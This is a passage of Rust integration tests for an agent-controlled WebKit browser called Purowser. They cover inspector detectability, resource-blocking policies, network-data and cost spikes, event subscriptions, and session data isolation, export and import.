    eprintln!("human raw: {}", raw.chars().take(300).collect::<String>());
    let human = parse(&raw);
    assert!(human.is_object(), "{human}");

    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "detector"}));
    let run = |a: &mut Agent, p: &Value| -> Value {
        let tree = a.ok("tree.view", json!({"page": p}));
        let r = node(&tree, "button", "Run checks")["ref"].clone();
        a.ok("act.click", json!({"page": p, "target": {"ref": r}}));
        std::thread::sleep(Duration::from_millis(500));
        parse(
            a.ok("tree.read", json!({"page": p}))["text"]
                .as_str()
                .unwrap_or_default(),
        )
    };
    let tab_of = |p: &Value| -> u64 {
        p.as_str()
            .unwrap()
            .rsplit('.')
            .next()
            .unwrap()
            .parse()
            .unwrap()
    };
    let mut modes: Vec<(&str, Value)> = vec![];
    let p = a.ok("page.open", json!({"url": fx.url("/detect")}))["page"].clone();
    modes.push(("agent tab", run(&mut a, &p)));

    let q = a.ok("page.open", json!({"url": fx.url("/detect")}))["page"].clone();
    let attach = |app: &mut App, tab: u64, js: &str| {
        for _ in 0..40 {
            if let Ok(v) = app.try_call(Command::InspectorEval {
                tab: Some(tab),
                js: js.into(),
            }) && v != Value::Null
            {
                return v;
            }
            std::thread::sleep(Duration::from_millis(250));
        }
        Value::Null
    };
    attach(
        &mut app,
        tab_of(&q),
        "typeof WI !== 'undefined' && WI.mainTarget ? 'ready' : null",
    );
    a.ok("page.reload", json!({"page": q}));
    modes.push(("inspector, defaults", run(&mut a, &q)));

    let r = a.ok("page.open", json!({"url": fx.url("/detect")}))["page"].clone();
    attach(
        &mut app,
        tab_of(&r),
        "typeof WI !== 'undefined' && WI.mainTarget ? 'ready' : null",
    );
    a.ok("page.reload", json!({"page": r}));
    // Off once the frontend has turned them on for the reloaded page (turned off before, a frontend still attaching
    // turned them on again, and the page stopped at its `debugger` statement).
    attach(
        &mut app,
        tab_of(&r),
        "typeof WI !== 'undefined' && WI.mainTarget && WI.debuggerManager && WI.debuggerManager.debuggerEnabled !== undefined ? 'ready' : null",
    );
    std::thread::sleep(Duration::from_millis(300));
    attach(
        &mut app,
        tab_of(&r),
        "['ConsoleAgent', 'DebuggerAgent'].forEach((a) => { const x = WI.mainTarget[a]; if (x && x.disable) x.disable(); }); 'ok'",
    );
    modes.push(("inspector, console + debugger off", run(&mut a, &r)));

    let o = a.ok("page.open", json!({"url": fx.url("/detect")}))["page"].clone();
    let since = a.ok("events.poll", json!({}))["next"].clone();
    a.ok("page.observe", json!({"page": o, "on": true}));
    modes.push(("observe mode", run(&mut a, &o)));
    let seen = a.ok(
        "events.poll",
        json!({"since": since, "page": o, "timeout_ms": 1000}),
    )["events"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|e| e["kind"] == "page.observed")
        .map(|e| e["data"]["kind"].as_str().unwrap_or_default().to_string())
        .collect::<Vec<_>>();
    assert!(!seen.is_empty(), "observe mode reported nothing");

    // A watched page, after a cross-site navigation brought it a new page process (where the frontend turns the
    // console and debugger on for itself): as an unwatched agent tab on the same HTTPS page.
    let loaded = |a: &mut Agent, p: &Value, url: &str| {
        let t = Instant::now();
        while !a.ok("page.list", json!({}))["pages"]
            .as_array()
            .unwrap()
            .iter()
            .any(|x| {
                x["page"] == *p
                    && x["url"] == url
                    && x["title"] == "Detector"
                    && x["loading"] == false
            })
        {
            assert!(t.elapsed() < Duration::from_secs(15), "{url} didn't load");
            std::thread::sleep(Duration::from_millis(50));
        }
    };
    let s = a.ok("page.open", json!({"url": "https://fixture.test/detect"}))["page"].clone();
    loaded(&mut a, &s, "https://fixture.test/detect");
    let unwatched = run(&mut a, &s);
    let w = a.ok("page.open", json!({"url": "https://other.test/detect"}))["page"].clone();
    loaded(&mut a, &w, "https://other.test/detect");
    assert_eq!(a.ok("net.watch", json!({"page": w}))["watching"], true);
    a.ok(
        "page.navigate",
        json!({"page": w, "url": "https://fixture.test/detect"}),
    );
    loaded(&mut a, &w, "https://fixture.test/detect");
    let watched = run(&mut a, &w);
    assert!(unwatched.is_object(), "{unwatched}");
    let differ: Vec<String> = unwatched
        .as_object()
        .unwrap()
        .keys()
        .filter(|k| *k != "perfListenersMs" && watched.get(k.as_str()) != unwatched.get(k.as_str()))
        .map(|k| {
            format!(
                "{k}: unwatched {} | watched {}",
                unwatched[k.as_str()],
                watched[k.as_str()]
            )
        })
        .collect();
    assert!(
        differ.is_empty(),
        "a watched page shows in its JS world:\n{}",
        differ.join("\n")
    );

    let mut report = vec![format!(
        "human: perfListenersMs {}",
        human["perfListenersMs"]
    )];
    for (mode, got) in &modes {
        let keys: Vec<String> = human
            .as_object()
            .unwrap()
            .keys()
            .filter(|k| *k != "perfListenersMs" && got.get(k.as_str()) != human.get(k.as_str()))
            .map(|k| {
                let (h, g) = (human[k.as_str()].to_string(), got[k.as_str()].to_string());
                let cut = |s: &str| s.chars().take(160).collect::<String>();
                format!("    {k}: human {} | {mode}: {}", cut(&h), cut(&g))
            })
            .collect();
        report.push(format!(
            "{mode}: {} difference(s), perfListenersMs {}\n{}",
            keys.len(),
            got["perfListenersMs"],
            keys.join("\n")
        ));
    }
    eprintln!("IT-245 report\n{}", report.join("\n"));
    // The inspector with its defaults pauses the page at a `debugger` statement once it has fully attached (it
    // did here only after loads started waiting to be ready): reported, not required. Purowser attaches with the
    // console and debugger agents off (D-40), and that mode must be clean.
    assert!(
        report
            .iter()
            .skip(1)
            .filter(|r| !r.starts_with("inspector, defaults:"))
            .all(|r| r.contains(": 0 difference(s)")),
        "a mode shows in the page's JS world:\n{}",
        report.join("\n")
    );

    // Observe mode reports what the page does, in order.
    let w = a.ok("page.open", json!({"url": fx.url("/observe")}))["page"].clone();
    let loaded = a.ok("events.poll", json!({}))["next"].clone();
    a.ok("page.observe", json!({"page": w, "on": true}));
    // The reload that turns it on: the button's click listener, added by the page's script.
    let at_load = a.ok(
        "events.poll",
        json!({"since": loaded, "page": w, "timeout_ms": 1000}),
    )["events"]
        .clone();
    assert!(
        at_load
            .as_array()
            .unwrap()
            .iter()
            .any(|e| e["kind"] == "page.observed"
                && e["data"]["kind"] == "listener"
                && e["data"]["type"] == "click"
                && e["data"]["tag"] == "BUTTON"),
        "{at_load}"
    );
    let since = a.ok("events.poll", json!({}))["next"].clone();
    let tree = a.ok("tree.view", json!({"page": w}));
    let go = node(&tree, "button", "Go")["ref"].clone();
    a.ok("act.click", json!({"page": w, "target": {"ref": go}}));
    a.ok(
        "wait.text",
        json!({"page": w, "text": "done", "timeout_ms": 5000}),
    );
    let kinds: Vec<String> = a.ok(
        "events.poll",
        json!({"since": since, "page": w, "timeout_ms": 1000}),
    )["events"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|e| e["kind"] == "page.observed")
        .map(|e| e["data"]["kind"].as_str().unwrap_or_default().to_string())
        .collect();
    assert_eq!(
        kinds,
        ["history", "storage", "xhr", "fetch"],
        "after the click"
    );
    app.quit();
}

/// IT-246: resource policies (D-25). With images, fonts, media and trackers blocked, an agent's tabs (new and
/// already open) load none of them, while the user's tab loads everything; clearing the policy brings them back.
#[test]
#[ignore]
fn it246_resource_policies() {
    use serde_json::json;
    let fx = Fixtures::start();
    let port = fx.port();
    let hosts =
        format!("fixture.test:{port}=127.0.0.1:{port},chartbeat.com:{port}=127.0.0.1:{port}");
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_NET_HOSTS", &hosts)],
    );
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "lean"}));
    let heavy = |q: &str| format!("http://fixture.test:{port}/heavy-resources?{q}");
    // What the load with query `q` asked for under /r/: every load asks for its own URLs, matched by URL (a
    // third-party request's page is best effort), after a moment for late requests.
    let loaded = |a: &mut Agent, q: &str| -> Vec<String> {
        std::thread::sleep(Duration::from_millis(1500));
        let mut got: Vec<String> = a.ok("net.list", json!({"url": format!("?{q}")}))["exchanges"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|e| {
                let last = e["url"].as_str()?.split("/r/").nth(1)?;
                Some(last.split('?').next()?.to_owned())
            })
            .collect();
        got.sort();
        got.dedup();
        got
    };
    let all = ["clip.mp4", "font.woff2", "pic.png", "track.js"];
    let p = a.ok("page.open", json!({"url": heavy("a")}))["page"].clone();
    assert_eq!(loaded(&mut a, "a"), all, "without a policy");

    // A light tab (opened to be read for its text) loads no images, fonts or media, with no policy for the others.
    a.ok("page.open", json!({"url": heavy("light"), "light": true}));
    assert_eq!(loaded(&mut a, "light"), ["track.js"], "a light tab");
    a.ok("page.open", json!({"url": heavy("plain")}));
    assert_eq!(
        loaded(&mut a, "plain"),
        all,
        "the agent's other tabs load everything"
    );

    let set = a.ok(
        "resources.block",
        json!({"kinds": ["image", "font", "media", "tracker"]}),
    );
    assert_eq!(set["kinds"], json!(["font", "image", "media", "tracker"]));
    a.ok("page.open", json!({"url": heavy("b")}));
    assert!(loaded(&mut a, "b").is_empty(), "an agent's new tab");
    a.ok("page.navigate", json!({"page": p, "url": heavy("c")}));
    assert!(
        loaded(&mut a, "c").is_empty(),
        "an agent's tab open before the policy"
    );

    assert_eq!(
        a.ok("resources.block", json!({"kinds": []}))["kinds"],
        json!([])
    );
    a.ok("page.open", json!({"url": heavy("e")}));
    assert_eq!(loaded(&mut a, "e"), all, "cleared");
    assert_eq!(
        a.call("resources.block", json!({"kinds": ["videos"]})),
        Err("invalid_request".into())
    );

    // Never the user's tab: with the policy on, it loads everything (the page's own resource timing; its traffic
    // isn't listed to agents).
    a.ok(
        "resources.block",
        json!({"kinds": ["image", "font", "media", "tracker"]}),
    );
    app.call(Command::Navigate { text: heavy("u") });
    app.wait(None, "finished", 0);
    std::thread::sleep(Duration::from_millis(1500));
    let user = app.eval(
        "String(performance.getEntriesByType('resource').filter((e) => e.name.includes('/r/')).length)",
    );
    assert_eq!(user, "4", "the user's tab has no resource policy");
    app.quit();
}

/// spike (not an IT; needs the internet): can WebKit's Web Inspector, connected to a page without being shown,
/// give the page's network data, including bodies, for a host the proxy can't decrypt (github.com, HSTS preload)?
/// Run: `PUROWSER_SPIKE=1 cargo xtask it -- s2_04 --nocapture` (skipped otherwise).
#[test]
#[ignore]
fn inspector_network_data() {
    use pw_hooks::Command;
    if std::env::var_os("PUROWSER_SPIKE").is_none() {
        eprintln!("skipped: set PUROWSER_SPIKE=1 (needs the internet)");
        return;
    }
    let profile = tempfile::tempdir().unwrap();
    std::fs::write(profile.path().join("network-decrypt"), b"").unwrap();
    let mut app = App::launch_in(profile, &["https://github.com/"]);
    std::thread::sleep(Duration::from_secs(5));
    // A common "are DevTools open" check: logging an object whose getter runs only if a console formats it.
    let probe = "window.__pwSeen = false; const o = new Image(); Object.defineProperty(o, 'id', {get() { window.__pwSeen = true; return 'x'; }}); console.log(o); console.log({get x() { window.__pwSeen = true; return 1; }}); 'ok'";
    app.eval(probe);
    std::thread::sleep(Duration::from_millis(1500));
    eprintln!(
        "detection before connecting: {}",
        app.eval("String(window.__pwSeen)")
    );
    let insp = |app: &mut App, js: &str| {
        app.try_call(Command::InspectorEval {
            tab: None,
            js: js.into(),
        })
    };
    // Connect, then wait for the frontend to come up.
    let t = Instant::now();
    let ready = loop {
        match insp(
            &mut app,
            "typeof WI === 'object' && !!WI.networkManager && !!WI.networkManager.mainFrame",
        ) {
            Ok(v) if v.as_str() == Some("1") || v.as_str() == Some("true") => break true,
            _ if t.elapsed() > Duration::from_secs(20) => break false,
            _ => std::thread::sleep(Duration::from_millis(300)),
        }
    };
    eprintln!("frontend ready={ready} after {:?}", t.elapsed());
    assert!(ready, "the inspector frontend didn't come up");
    // Only the network data is wanted: turn off what formats the page's console output.
    let off = insp(
        &mut app,
        "(() => { const t = WI.mainTarget; const done = []; for (const a of ['ConsoleAgent', 'LogAgent', 'DebuggerAgent']) { if (t[a] && t[a].disable) { t[a].disable(); done.push(a); } } return done.join(','); })()",
    );
    eprintln!("disabled: {off:?}");
    let shape = insp(
        &mut app,
        r#"(() => { try {
          const f = WI.networkManager.mainFrame;
          const proto = (o) => Object.getOwnPropertyNames(Object.getPrototypeOf(o)).join(',');
          return JSON.stringify({nm: proto(WI.networkManager).slice(0, 900), frame: proto(f).slice(0, 900),
            frameKeys: Object.keys(f).join(','), main: f.mainResource ? proto(f.mainResource).slice(0, 900) : null});
        } catch (e) { return 'ERR ' + e + ' ' + e.stack; } })()"#,
    );
    eprintln!(
        "shape: {}",
        shape
            .as_ref()
            .map(|v| v.to_string())
            .unwrap_or_else(|e| e.clone())
    );
    // Requests are recorded from the moment it is connected: load again.
    app.eval("location.reload(); 'ok'");
    std::thread::sleep(Duration::from_secs(6));
    let list = insp(
        &mut app,
        r#"(() => { try {
          const out = [];
          const arr = (c) => c.items ? [...c.items] : (c.toArray ? c.toArray() : [...c]);
          const walk = (f) => {
            for (const r of [f.mainResource, ...arr(f.resourceCollection)]) {
              if (r) out.push({url: r.url, type: r.type, status: r.statusCode, mime: r.mimeType,
                               reqHeaders: Object.keys(r.requestHeaders || {}).filter(k => /cookie|authorization|csrf/i.test(k))});
            }
            for (const c of arr(f.childFrameCollection)) walk(c);
          };
          walk(WI.networkManager.mainFrame);
          window.__pwBodies = 'pending';
          const main = WI.networkManager.mainFrame.mainResource;
          const xhr = out.find(r => r.type === 'resource-type-fetch' || r.type === 'resource-type-xhr' || /fetch|xhr/i.test(r.type));
          const pick = [main, ...arr(WI.networkManager.mainFrame.resourceCollection).filter(r => /fetch|xhr/i.test(r.type))].slice(0, 3);
          const body = (r) => {
            const agent = r.target && r.target.NetworkAgent;
            if (!agent) return Promise.resolve({url: r.url, error: 'no NetworkAgent'});
            return agent.getResponseBody(r.requestIdentifier).then(
              (b) => ({url: r.url, base64: b.base64Encoded, len: (b.body || '').length, head: String(b.body || '').slice(0, 80)}),
              (e) => ({url: r.url, error: String(e)}));
          };
          Promise.all(pick.map(body))
            .then(b => window.__pwBodies = JSON.stringify(b), e => window.__pwBodies = 'error ' + e);
          return JSON.stringify({count: out.length, sample: out.slice(0, 6), types: [...new Set(out.map(r => r.type))]});
        } catch (e) { return 'ERR ' + e + ' ' + e.stack; } })()"#,
    );
    eprintln!(
        "resources: {}",
        list.as_ref()
            .map(|v| v.to_string())
            .unwrap_or_else(|e| e.clone())
    );
    let t = Instant::now();
    let bodies = loop {
        let b = insp(&mut app, "window.__pwBodies").unwrap_or_default();
        if b.as_str() != Some("pending") || t.elapsed() > Duration::from_secs(30) {
            break b;
        }
        std::thread::sleep(Duration::from_millis(300));
    };
    eprintln!("bodies: {bodies}");
    app.eval(probe);
    std::thread::sleep(Duration::from_millis(1500));
    eprintln!(
        "detection while connected: {}",
        app.eval("String(window.__pwSeen)")
    );
    // A `debugger;` statement must not pause the page (a known DevTools trap).
    let t = Instant::now();
    let r = app.try_call(Command::Eval { tab: None, js: "(() => { const a = performance.now(); debugger; return String(Math.round(performance.now() - a)); })()".into() });
    eprintln!("debugger statement: {r:?} in {:?}", t.elapsed());
    // Whether the page itself can tell (a few common signals).
    eprintln!(
        "page sees: {}",
        app.eval("JSON.stringify({webdriver: navigator.webdriver, devtoolsSize: outerWidth - innerWidth})")
    );
    app.quit();
}

/// cost: page load time and WebKit memory with and without the inspector attached (not shown, console and
/// debugger agents off). Run: `PUROWSER_SPIKE=1 cargo xtask it -- s2_04_cost --nocapture`.
#[test]
#[ignore]
fn inspector_cost() {
    use pw_hooks::Command;
    if std::env::var_os("PUROWSER_SPIKE").is_none() {
        eprintln!("skipped: set PUROWSER_SPIKE=1 (needs the internet)");
        return;
    }
    let url = std::env::var("S2_04_URL").unwrap_or_else(|_| "https://github.com/".into());
    // Resident memory (MB) of WebKit's processes: web content and networking.
    let webkit_mb = || -> f64 {
        let out = std::process::Command::new("ps")
            .args(["-axo", "rss=,comm="])
            .output()
            .unwrap();
        String::from_utf8_lossy(&out.stdout)
            .lines()
            .filter(|l| l.contains("com.apple.WebKit"))
            .filter_map(|l| l.split_whitespace().next()?.parse::<f64>().ok())
            .sum::<f64>()
            / 1024.0
    };
    let runs = |inspect: bool| -> (Vec<f64>, f64) {
        let profile = tempfile::tempdir().unwrap();
        let mut app = App::launch_in(profile, &[&url]);
        std::thread::sleep(Duration::from_secs(4));
        if inspect {
            let t = Instant::now();
            while app
                .try_call(Command::InspectorEval {
                    tab: None,
                    js: "typeof WI === 'object' && !!WI.mainTarget".into(),
                })
                .ok()
                .and_then(|v| v.as_str().map(|s| s == "1" || s == "true"))
                != Some(true)
            {
                assert!(t.elapsed() < Duration::from_secs(20));
                std::thread::sleep(Duration::from_millis(200));
            }
            app.try_call(Command::InspectorEval {
                tab: None,
                js: "['ConsoleAgent','DebuggerAgent'].forEach(a => WI.mainTarget[a] && WI.mainTarget[a].disable()); 'ok'".into(),
            })
            .unwrap();
        }
        let mut loads = vec![];
        for _ in 0..5 {
            app.eval("location.reload(); 'ok'");
            std::thread::sleep(Duration::from_secs(5));
            let ms: f64 = app
                .eval("String(Math.round(performance.getEntriesByType('navigation')[0].loadEventEnd))")
                .parse()
                .unwrap_or(f64::NAN);
            loads.push(ms);
        }
        let mem = webkit_mb();
        app.quit();
        std::thread::sleep(Duration::from_secs(2));
        (loads, mem)
    };
    let (plain, plain_mb) = runs(false);
    let (inspected, inspected_mb) = runs(true);
    let median = |v: &[f64]| {
        let mut v = v.to_vec();
        v.sort_by(|a, b| a.partial_cmp(b).unwrap());
        v[v.len() / 2]
    };
    eprintln!("cost {url}");
    eprintln!("cost load ms without: {plain:?} median {}", median(&plain));
    eprintln!(
        "cost load ms with inspector: {inspected:?} median {}",
        median(&inspected)
    );
    eprintln!("cost WebKit memory MB without {plain_mb:.0}, with {inspected_mb:.0}");
}

/// IT-233: pushed events. A subscription delivers the agent's page events as JSON-RPC notifications on its
/// connection (filtered by kind and page), calls on the same connection keep working while events arrive, two
/// subscriptions are told apart, and after `events.unsubscribe` nothing more comes.
#[test]
#[ignore]
fn it233_event_subscription() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "subscriber"}));
    let pages = a.ok("events.subscribe", json!({"kinds": ["page."]}))["subscription"].clone();
    let closes = a.ok("events.subscribe", json!({"kinds": ["page.close"]}))["subscription"].clone();
    assert_ne!(pages, closes);
    let p = a.ok("page.open", json!({"url": fx.url("/page?title=Pushed")}))["page"].clone();
    // Arrive while (and after) other calls run on the same connection.
    a.ok(
        "page.navigate",
        json!({"page": p, "url": fx.url("/page?title=Again")}),
    );
    // Both loads (open, navigate) are pushed.
    let mut kinds: Vec<String> = vec![];
    let deadline = Instant::now() + Duration::from_secs(10);
    while kinds.iter().filter(|k| *k == "page.load").count() < 2 {
        assert!(Instant::now() < deadline, "pushed so far: {kinds:?}");
        let Some(n) = a.next_push(Duration::from_millis(500)) else {
            continue;
        };
        assert_eq!(n["method"], "event", "{n}");
        assert_eq!(
            n["params"]["subscription"], pages,
            "only the page. subscription matches: {n}"
        );
        assert_eq!(n["params"]["page"], p);
        kinds.push(n["params"]["kind"].as_str().unwrap().to_string());
    }
    assert!(kinds.iter().all(|k| k.starts_with("page.")), "{kinds:?}");
    // Stop the page. subscription; the close goes only to the other one.
    a.ok("events.unsubscribe", json!({"subscription": pages}));
    std::thread::sleep(Duration::from_millis(600));
    while a.next_push(Duration::from_millis(100)).is_some() {}
    a.ok("page.close", json!({"page": p}));
    let n = a
        .next_push(Duration::from_secs(5))
        .expect("page.close pushed");
    assert_eq!(n["params"]["subscription"], closes, "{n}");
    assert_eq!(n["params"]["kind"], "page.close");
    assert!(
        a.next_push(Duration::from_millis(800)).is_none(),
        "nothing for the stopped subscription"
    );
    assert_eq!(
        a.call("events.unsubscribe", json!({"subscription": pages})),
        Err("invalid_request".into())
    );
    // Someone else's page can't be subscribed to.
    let mut b = Agent::connect(app.profile());
    b.ok("hello", json!({"protocol": "0.1", "token": "other"}));
    let q = b.ok("page.open", json!({"url": fx.url("/page?title=Theirs")}))["page"].clone();
    assert_eq!(
        a.call("events.subscribe", json!({"page": q})),
        Err("forbidden".into())
    );

    // A subscriber that went away resumes with `since` and gets exactly what it missed.
    let last = n["params"]["seq"].as_u64().unwrap();
    drop(a);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "subscriber"}));
    let r = a.ok("page.open", json!({"url": fx.url("/page?title=Meanwhile")}))["page"].clone();
    a.ok("page.close", json!({"page": r}));
    let missed: Vec<u64> = a.ok("events.poll", json!({"since": last}))["events"]
        .as_array()
        .unwrap()
        .iter()
        .map(|e| e["seq"].as_u64().unwrap())
        .collect();
    assert!(!missed.is_empty());
    a.ok("events.subscribe", json!({"since": last}));
    let mut got = vec![];
    while got.len() < missed.len() {
        let n = a.next_push(Duration::from_secs(5)).expect("resumed events");
        got.push(n["params"]["seq"].as_u64().unwrap());
    }
    assert_eq!(got, missed, "no loss, no duplicates");
    assert!(a.next_push(Duration::from_millis(500)).is_none());
    app.quit();
}

/// A session daemon on a temporary sessions directory. Dropping it stops it, its hosts, and removes their site data.
struct TestDaemon {
    child: std::process::Child,
    socket: std::path::PathBuf,
    root: tempfile::TempDir,
}

impl TestDaemon {
    fn start() -> Self {
        Self::start_env(&[])
    }

    /// With extra environment for the daemon and the hosts it starts (e.g. `PUROWSER_NET_HOSTS`).
    fn start_env(env: &[(&str, &str)]) -> Self {
        let bundle = pw_stress::app::bundle_path().expect("PUROWSER_APP");
        let root = tempfile::tempdir().unwrap();
        static N: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);
        let n = N.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        let socket = std::env::temp_dir()
            .join("pw")
            .join(format!("t{}-{n}.sock", std::process::id()));
        let child = std::process::Command::new(bundle.join("Contents/MacOS/purowserd"))
            .arg("--root")
            .arg(root.path())
            .arg("--socket")
            .arg(&socket)
            .env("PUROWSER_BACKGROUND", "1")
            .env("PUROWSER_NO_DIALOGS", "1")
            .envs(env.iter().copied())
            .stderr(std::process::Stdio::null())
            .spawn()
            .unwrap();
        let deadline = Instant::now() + Duration::from_secs(10);
        while std::os::unix::net::UnixStream::connect(&socket).is_err() {
            assert!(Instant::now() < deadline, "daemon socket");
            std::thread::sleep(Duration::from_millis(50));
        }
        Self {
            child,
            socket,
            root,
        }
    }

    /// A connection to the daemon itself, past `hello`.
    fn control(&self) -> Agent {
        let mut a = Agent::over(std::os::unix::net::UnixStream::connect(&self.socket).unwrap());
        a.ok("hello", serde_json::json!({"protocol": "0.1"}));
        a
    }

    /// A connection to `session`'s host (started if needed), past `hello` as agent `token`.
    fn attach(&self, session: &Value, token: &str) -> Agent {
        let mut a = Agent::over(std::os::unix::net::UnixStream::connect(&self.socket).unwrap());
        a.ok("session.attach", serde_json::json!({"session": session}));
        a.ok(
            "hello",
            serde_json::json!({"protocol": "0.1", "token": token}),
        );
        a
    }

    fn session_dir(&self, session: &Value) -> std::path::PathBuf {
        self.root.path().join(session.as_str().unwrap())
    }
}

impl Drop for TestDaemon {
    fn drop(&mut self) {
        let _ = self.child.kill();
        let _ = self.child.wait();
        let _ = std::process::Command::new("pkill")
            .arg("-f")
            .arg(self.root.path().as_os_str())
            .status();
        std::thread::sleep(Duration::from_millis(300));
        pw_stress::app::remove_session_stores(self.root.path());
        let _ = std::fs::remove_file(&self.socket);
    }
}

/// Waits until `page`'s title is `title`.
fn wait_title(a: &mut Agent, page: &Value, title: &str) {
    let deadline = Instant::now() + Duration::from_secs(15);
    loop {
        let pages = a.ok("page.list", serde_json::json!({}))["pages"].clone();
        let t = pages
            .as_array()
            .unwrap()
            .iter()
            .find(|p| &p["page"] == page)
            .map(|p| p["title"].as_str().unwrap_or_default().to_string())
            .unwrap_or_default();
        if t == title {
            return;
        }
        assert!(
            Instant::now() < deadline,
            "title stayed {t:?}, wanted {title:?}"
        );
        std::thread::sleep(Duration::from_millis(100));
    }
}

/// Opens the store reader (under `base`, e.g. `http://127.0.0.1:port`) in a new tab and returns what it found
/// (`{"js_cookie": true, …}`).
fn read_stores(a: &mut Agent, base: &str) -> Value {
    let p = a.ok(
        "page.open",
        serde_json::json!({"url": format!("{base}/store/read")}),
    )["page"]
        .clone();
    wait_title(a, &p, "read");
    let text = a.ok(
        "tree.read",
        serde_json::json!({"page": p, "format": "text"}),
    )["text"]
        .as_str()
        .unwrap()
        .to_string();
    a.ok("page.close", serde_json::json!({"page": p}));
    let json = text
        .split("STORES ")
        .nth(1)
        .unwrap_or_else(|| panic!("no result: {text}"))
        .lines()
        .next()
        .unwrap();
    serde_json::from_str(json).unwrap_or_else(|_| panic!("{text}"))
}

/// IT-234 (spike on macOS): sessions' data stores. Every kind of site data written in
/// session A (HttpOnly cookie included) is invisible to session B at the same time; survives `kill -9` of A's host
/// and a cold start; and deleting the session deletes it (WebKit keeps it outside the session directory).
#[test]
#[ignore]
fn it234_session_stores() {
    use serde_json::json;
    let fx = Fixtures::start();
    let d = TestDaemon::start();
    let mut ctl = d.control();
    let a_id = ctl.ok("session.create", json!({"name": "A"}))["session"].clone();
    let b_id = ctl.ok("session.create", json!({"name": "B"}))["session"].clone();
    let mut a = d.attach(&a_id, "store");
    let p = a.ok("page.open", json!({"url": fx.url("/store/write")}))["page"].clone();
    wait_title(&mut a, &p, "written");
    let all = |v: &Value, want: bool| {
        ["js_cookie", "http_only", "local", "idb", "cache", "sw"]
            .iter()
            .filter(|k| v[**k] != want)
            .map(|k| k.to_string())
            .collect::<Vec<_>>()
    };
    let in_a = read_stores(&mut a, &fx.url(""));
    assert!(all(&in_a, true).is_empty(), "A reads its own data: {in_a}");
    assert_eq!(in_a["session"], false, "sessionStorage is per tab");
    let mut b = d.attach(&b_id, "store");
    let in_b = read_stores(&mut b, &fx.url(""));
    assert!(
        all(&in_b, false).is_empty(),
        "B sees none of A's data: {in_b}"
    );
    // A tab with a back list, to come back after the crash (checkpointed every second).
    let t = a.ok("page.open", json!({"url": fx.url("/page?title=One")}))["page"].clone();
    a.ok(
        "page.navigate",
        json!({"page": t, "url": fx.url("/page?title=Two")}),
    );

    // kill -9 of A's host after this long, then a cold start.
    let wait: u64 = std::env::var("PW_DURABLE_WAIT_MS")
        .ok()
        .and_then(|v| v.parse().ok())
        .unwrap_or(2_000)
        .max(1_100);
    std::thread::sleep(Duration::from_millis(wait));
    let pid: i32 = std::fs::read_to_string(d.session_dir(&a_id).join("host.pid"))
        .unwrap()
        .trim()
        .parse()
        .unwrap();
    unsafe { libc::kill(pid, libc::SIGKILL) };
    drop(a);
    let deadline = Instant::now() + Duration::from_secs(10);
    while ctl.ok("session.list", json!({}))["sessions"]
        .as_array()
        .unwrap()
        .iter()
        .any(|s| s["session"] == a_id && s["running"] == true)
    {
        assert!(Instant::now() < deadline, "host A still running");
        std::thread::sleep(Duration::from_millis(50));
    }
    let mut a = d.attach(&a_id, "store");
    let after = read_stores(&mut a, &fx.url(""));
    eprintln!("after kill -9 (+{wait} ms): {after}");
    assert!(
        all(&after, true).is_empty(),
        "A's data after kill -9 and a cold start: {after}"
    );
    // The agent's tabs came back (new ids), with their back lists.
    let pages = a.ok("page.list", json!({}))["pages"].clone();
    let two = pages
        .as_array()
        .unwrap()
        .iter()
        .find(|p| p["title"] == "Two")
        .unwrap_or_else(|| panic!("tab not restored: {pages}"))["page"]
        .clone();
    a.ok("page.back", json!({"page": two}));
    wait_title(&mut a, &two, "One");

    // Deleting the session deletes its site data too.
    let id = std::fs::read_to_string(d.session_dir(&a_id).join("datastore.id")).unwrap();
    let store = std::path::PathBuf::from(std::env::var_os("HOME").unwrap())
        .join("Library/WebKit/dev.purowser.Purowser/WebsiteDataStore")
        .join(id.trim().to_ascii_lowercase());
    assert!(store.exists(), "{}", store.display());
    drop(a);
    ctl.ok("session.delete", json!({"session": a_id}));
    assert!(!d.session_dir(&a_id).exists());
    assert!(
        !store.exists(),
        "site data left behind in {}",
        store.display()
    );
}

/// IT-235: moving site data between sessions (2.8 export / import). What session A wrote — cookies (HttpOnly
/// included), localStorage, IndexedDB with values JSON can't hold (Date, Uint8Array, Map) and an index — arrives in a
/// fresh session C from an encrypted blob; a wrong key is refused; in the user's browser the user decides.
#[test]
#[ignore]
fn it235_site_data_export_import() {
    use serde_json::json;
    let fx = Fixtures::start();
    // A real-looking host (loopback pages bypass the proxy, and cookies travel through it).
    let host = format!("fixture.test:{}", fx.port());
    let hosts = format!("{host}=127.0.0.1:{}", fx.port());
    let base = format!("http://{host}");
    let d = TestDaemon::start_env(&[("PUROWSER_NET_HOSTS", &hosts)]);
    let mut ctl = d.control();
    let a_id = ctl.ok("session.create", json!({"name": "A"}))["session"].clone();
    let c_id = ctl.ok("session.create", json!({"name": "C"}))["session"].clone();
    let mut a = d.attach(&a_id, "mover");
    let p = a.ok("page.open", json!({"url": format!("{base}/store/write")}))["page"].clone();
    wait_title(&mut a, &p, "written");
    let before = read_stores(&mut a, &base);
    assert_eq!(before["idb_types"], true, "{before}");
    assert_eq!(before["http_only"], true, "{before}");
    let exported = a.ok("session.export", json!({}));
    assert_eq!(exported["cookies"], 2, "{exported}");
    assert_eq!(exported["origins"], 1, "{exported}");
    assert!(exported["records"].as_u64().unwrap() >= 3, "{exported}");
    assert_eq!(exported["partial"], 0);

    let mut c = d.attach(&c_id, "mover");
    let empty = read_stores(&mut c, &base);
    assert_eq!(empty["local"], false, "C starts empty: {empty}");
    assert_eq!(
        c.call(
            "session.import",
            json!({"blob": exported["blob"], "key": "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA="})
        ),
        Err("invalid_request".into()),
        "wrong key"
    );
